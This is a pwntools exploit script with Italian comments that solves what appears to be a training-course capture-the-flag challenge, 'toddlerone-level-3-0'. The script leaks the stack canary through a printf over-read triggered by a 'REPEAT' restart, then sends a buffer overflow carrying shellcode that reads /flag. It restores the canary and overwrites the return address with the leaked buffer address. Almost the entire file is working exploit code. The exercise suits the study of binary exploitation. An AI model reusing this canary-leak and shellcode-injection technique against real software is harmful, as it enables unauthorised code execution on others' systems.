from pwn import *

context.arch = 'amd64' #da mettere sempre con shellcode
elf = ELF("/challenge/toddlerone-level-3-0")
p = elf.process() #NON METTERE SETUID = FALSE

#base pointer (RBP) + 8 - input buff (DA LOG)
#secondo argomento read (da Ghidra)

#c'é canary e si chiama local_10 -> 16 dal ret addr (quindi 8 dal rbp)
#canary lo riconosco da in_FS_OFFSET

#distanza tra buffer e canary 0x98 - 0x10 -> 0x88
dist_can = 0x88

#guardo in fondo e vedo che fa un controllo con strstr e cerca nel buff REPEAT
# se lo trova allora riavvia la challenge, altrimenti goodbye

#c'é un printf che mi ristampa il contenuto del mio buffer come stringa quindi posso 
# non mettere il terminatore di stringa e mi stampa anche la roba dopo
#iniziamo a costruire il payload per leakeare il canary
PAYLOAD = b'REPEAT'.ljust(dist_can + 1, b'A') #cosi non devo fare la differenza con REPEAT per riempire il buffer
# +1 perché il primo byte del canary é 0, vado a quello dopo 

#mando la size
p.sendlineafter('Payload size:', f"{len(PAYLOAD)}")
#mando il payload
p.sendlineafter('Send your payload', PAYLOAD)

#vado a prendere cosí le cose dopo il yousaid e il payload che ho mandato, quindi prendo il canary
p.recvuntil(b'You said: ' + PAYLOAD)
canary = p.recv(7) #prendo i 7 byte successivi che é il canary senza lo 0 davanti
canary = b'\x00' + canary # infatti ora ci aggiungo lo zero davanti


#prendo dal log input buffer
p.recvuntil(b"The input buffer begins at 0x")
buff_addr = p64(int(p.recvuntil(b',').decode()[:-1],16))


SHELLCODE = asm(shellcraft.cat('/flag'))
PAYLOAD = SHELLCODE.ljust(dist_can,b'A') + canary + b'A'*8 + buff_addr   #shellcode (lo riempio fino al canary, byte successivo), il canary che ho trovato prima, 8 byte giá occupati dal canary che ho scritto e poi il buff_addr che sovrascire il ret addr 

#mando la size
p.sendlineafter('Payload size:', f"{len(PAYLOAD)}")
#mando il payload
p.sendlineafter('Send your payload', PAYLOAD)


p.interactive()